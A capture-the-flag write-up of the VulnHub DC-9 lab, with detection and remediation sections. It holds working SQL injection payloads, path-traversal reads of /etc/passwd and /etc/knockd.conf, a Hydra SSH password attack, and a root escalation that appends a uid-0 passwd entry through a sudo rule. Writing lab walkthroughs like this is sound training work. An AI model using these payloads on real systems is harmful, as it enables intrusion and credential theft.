---
title: "DC-9: UNION SQLi to Port Knocking to Root via a Sudo File-Append Tool"
type: lab
section: "Extra practice: EH practical exam prep"
source: VulnHub
attack: [T1595.001, T1190, T1110.002, T1110.004, T1078, T1552.001, T1205.001, T1548.003]
tools: [netdiscover, Nmap, Burp Suite, CrackStation, knock, Hydra, SSH, OpenSSL]
tags: [vulnhub, boot2root, sql-injection, lfi, port-knocking, credential-reuse, sudo, privilege-escalation]
---

# DC-9: UNION SQLi to Port Knocking to Root via a Sudo File-Append Tool

## Objective

Fully compromise DC-9 (VulnHub), the last box in the series, from my own Kali machine on a VirtualBox host-only network. The box has one flag and needs root.

## Environment

- Attacker: Kali Linux on the VirtualBox host-only network
- Target: DC-9 (VulnHub), 192.168.56.121, mapped to `dc9` in `/etc/hosts`

## What I did

1. Found the target with a netdiscover ARP scan, added `192.168.56.121 dc9` to `/etc/hosts` and ran a service scan (`-A` covers Nmap's 1,000 most common ports):
   ```
   nmap -A dc9
   ```
   Only port 80 was open (Apache 2.4.38, "Example.com - Staff Details"). Port 22 (SSH) was **filtered**, not closed, which means that a firewall was dropping the traffic. That mattered later.

2. The site's **Search** page looks up staff by first or last name. In Burp Suite, searching for `' or 1=1--` returned every staff record, which confirmed SQL injection. The query results appear directly on the page, so this is in-band injection, not blind.

3. Found the number of columns with a UNION query:
   ```
   search=' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL
   ```
   Six columns matched, and the last one is shown on the page as "Email".

4. Used that column to read `information_schema`, one item at a time:
   ```
   ' UNION SELECT NULL,NULL,NULL,NULL,NULL,schema_name FROM information_schema.schemata #
   ' UNION SELECT NULL,NULL,NULL,NULL,NULL,concat(table_name) FROM information_schema.tables WHERE table_schema='Staff' #
   ' UNION SELECT NULL,NULL,NULL,NULL,NULL,concat(table_name) FROM information_schema.tables WHERE table_schema='users' #
   ```
   There were two databases of interest: `Staff` (tables `StaffDetails` and `Users`) and `users` (table `UserDetails`).

5. Read the login from `Staff.Users`:
   ```
   ' UNION SELECT NULL,NULL,NULL,NULL,NULL,group_concat(username,"|",password) FROM Staff.Users #
   ```
   This returned `admin` with an unsalted MD5 hash, which CrackStation resolved at once.

6. Read the columns of `UserDetails` and dumped its usernames and passwords the same way. The passwords were in plain text.

7. Logged in to the site as `admin`. The Manage page showed "File does not exist" at the bottom. I tested it for local file inclusion (LFI) with a `file` parameter:
   ```
   manage.php?file=../../../../etc/passwd
   ```
   It returned the password file, with a long list of local accounts whose names matched the staff in the database.

8. SSH was filtered, so I checked whether the box used port knocking, by reading the configuration file of `knockd` through the same LFI:
   ```
   manage.php?file=../../../../etc/knockd.conf
   ```
   It showed the exact sequence of ports that opens SSH.

9. Sent the knock sequence from Kali:
   ```
   knock dc9 7469 8475 9842
   ```
   SSH was reachable from then on.

10. Put usernames and passwords from the database into two files and ran Hydra against SSH:
    ```
    hydra -L users.txt -P pass.txt ssh://dc9
    ```
    Three logins worked: `joeyt`, `chandlerb` and `janitor`.

11. Logged in as `janitor`. The home directory contained a hidden folder, `.secrets-for-putin`.

12. Ran Hydra again with a fourth username and password. All four logins worked, and the new one was `fredf`. The password that worked for `fredf` isn't the one stored for him in `UserDetails`.

13. Logged in as `fredf`. `sudo -l` showed a NOPASSWD rule for a custom program:
    ```
    User fredf may run the following commands on dc-9:
        (root) NOPASSWD: /opt/devstuff/dist/test/test
    ```
    Run without arguments, it printed `Usage: python test.py read append`: it reads one file and appends its contents to another. Through `sudo`, it does that as root, with both paths chosen by the user.

14. Used it to append a new user with root's user ID to `/etc/passwd`, the same idea as `teehee` on [DC-4](lab-dc4.md):
    ```
    openssl passwd -6 -salt hacker password123
    echo 'hacker:<generated hash>:0:0:root:/root:/bin/bash' > /tmp/hacker_entry
    sudo /opt/devstuff/dist/test/test /tmp/hacker_entry /etc/passwd
    su hacker
    ```
    `whoami` returned `root`.

15. Read `/root/theflag.txt`, which says that this is the last challenge in the DC series.

## What I found

This was the longest chain in the series, and no step needed a public CVE:

- The staff search was open to UNION-based SQL injection without a login. A browser and Burp Suite were enough.
- The admin password was stored as an unsalted MD5 hash and was already in a public lookup table.
- The admin area had an LFI, which exposed the list of accounts and the port-knocking sequence.
- Port knocking hid SSH, but only for as long as the sequence stayed secret.
- A second database held staff passwords in plain text, and several of them also worked for SSH.
- A `sudo` rule let `fredf` append any file to any other file as root, which has the same effect as the `teehee` rule on DC-4.

## How I found it

**Recon and blind SQL injection**

![ARP scan of the host-only network](images/dc9/01.png)
![/etc/hosts entry for dc9](images/dc9/02.png)
![nmap -A against dc9 — only Apache open, SSH filtered](images/dc9/03.png)
![the Example.com Staff Details homepage](images/dc9/04.png)
![the Search page, baseline test query](images/dc9/05.png)
![Burp: ' OR 1=1-- returning every staff record](images/dc9/06.png)
![Burp: UNION SELECT with five NULL columns confirming the injection](images/dc9/07.png)
![enumerating information_schema.schemata through the UNION point](images/dc9/08.png)
![enumerating table names in the Staff schema — Users and UserDetails found](images/dc9/09.png)

**Credential dump, LFI, and port knocking**

![dumping username/password pairs from Staff.Users via the UNION point](images/dc9/10.png)
![cracking the recovered MD5 hash on CrackStation](images/dc9/11.png)
![enumerating columns of the UserDetails table](images/dc9/12.png)
![enumerating UserDetails' own column names — username, password, etc.](images/dc9/13.png)
![dumping the full UserDetails username/password set via the UNION point](images/dc9/14.png)
![authenticated LFI — /etc/passwd read via the admin Manage file viewer](images/dc9/15.png)
![LFI reading /etc/knockd.conf — the port-knock sequence exposed](images/dc9/16.png)
![performing the knock sequence from Kali](images/dc9/17.png)
![building users.txt and pass.txt from the recovered account/password data](images/dc9/18.png)

**Brute forcing, privilege escalation, root**

![hydra finding multiple valid SSH credentials from the recovered password set](images/dc9/19.png)
![SSH as janitor, confirming shell access after the knock opened the port](images/dc9/20.png)
![a second hydra pass turning up a fourth valid credential](images/dc9/21.png)
![SSH as fredf, sudo -l exposing the NOPASSWD test binary](images/dc9/22.png)
![generating a root-equivalent passwd entry and appending it via the sudo test binary](images/dc9/23.png)
![root shell confirmed, flag file read — the final DC box](images/dc9/24.png)

## MITRE ATT&CK mapping

| Tactic | Technique | How it applies here |
|---|---|---|
| Reconnaissance | [T1595.001 Active Scanning: Scanning IP Blocks](https://attack.mitre.org/techniques/T1595/001/) | netdiscover host sweep and Nmap service scan |
| Initial Access | [T1190 Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/) | UNION-based SQL injection, then LFI in `manage.php` |
| Credential Access | [T1110.002 Brute Force: Password Cracking](https://attack.mitre.org/techniques/T1110/002/) | MD5 hash looked up on CrackStation |
| Credential Access | [T1110.004 Brute Force: Credential Stuffing](https://attack.mitre.org/techniques/T1110/004/) | Username and password pairs from the database tried against SSH with Hydra |
| Initial Access | [T1078 Valid Accounts](https://attack.mitre.org/techniques/T1078/) | Logins as `admin`, `janitor` and `fredf` |
| Credential Access | [T1552.001 Unsecured Credentials: Credentials In Files](https://attack.mitre.org/techniques/T1552/001/) | Knock sequence read from `/etc/knockd.conf` |
| Command and Control | [T1205.001 Traffic Signaling: Port Knocking](https://attack.mitre.org/techniques/T1205/001/) | Knock sequence sent to open SSH; here the knocking was the box's own access control |
| Privilege Escalation | [T1548.003 Abuse Elevation Control Mechanism: Sudo and Sudo Caching](https://attack.mitre.org/techniques/T1548/003/) | NOPASSWD `sudo` rule for a file-append program |

## Detection

- **SQL injection on the search field:** a `search` value with an unbalanced quote or keywords such as `UNION`, `SELECT` or `information_schema`. It is sent in a POST body, so this needs a WAF or application logging. Many different payloads from one source in a short time is a signal on its own.
- **Hash cracking:** the target can't log this. The control is proper password storage: a unique salt and a slow hash such as Argon2id, never plain MD5.
- **LFI:** a `file` parameter that contains `../` or an absolute path appears in the access log and is never a normal administrator action.
- **Port knocking:** connection attempts to 7469, 8475 and 9842 in order, then an SSH login. The sequence is a shared secret in a file, so treat knocking as a minor extra layer, not as authentication.
- **SSH password attack:** several usernames from one source in a short time, followed by successes, in the `sshd` log. When the attacker already has working passwords there may be very few failures, so look at the successes too.
- **Sudo escalation:** `sudo` starting a program with `/etc/passwd` as an argument.

The first Sigma rule in [DC-4](lab-dc4.md#detection) covers this step too, because the command `sudo` starts here also has `/etc/passwd` in its arguments.

## Fix/remediation

- Use parameterised queries for the staff search.
- Store passwords with a salted, slow hash, never in plain text or MD5.
- Remove the `file` parameter from `manage.php`, or map a short list of allowed names to files.
- Protect SSH with keys and firewall rules, not only with port knocking, and don't reuse application passwords for system accounts.
- Remove the `sudo` rule for the file-append program, or fix both paths inside the program so that the user can't choose them.

## Tools used

netdiscover, Nmap, Burp Suite, CrackStation, `knock`, Hydra, SSH and OpenSSL (to generate the new password hash).

---

[← DC-8](lab-dc8.md) · [All EH practical exam prep labs](README.md)
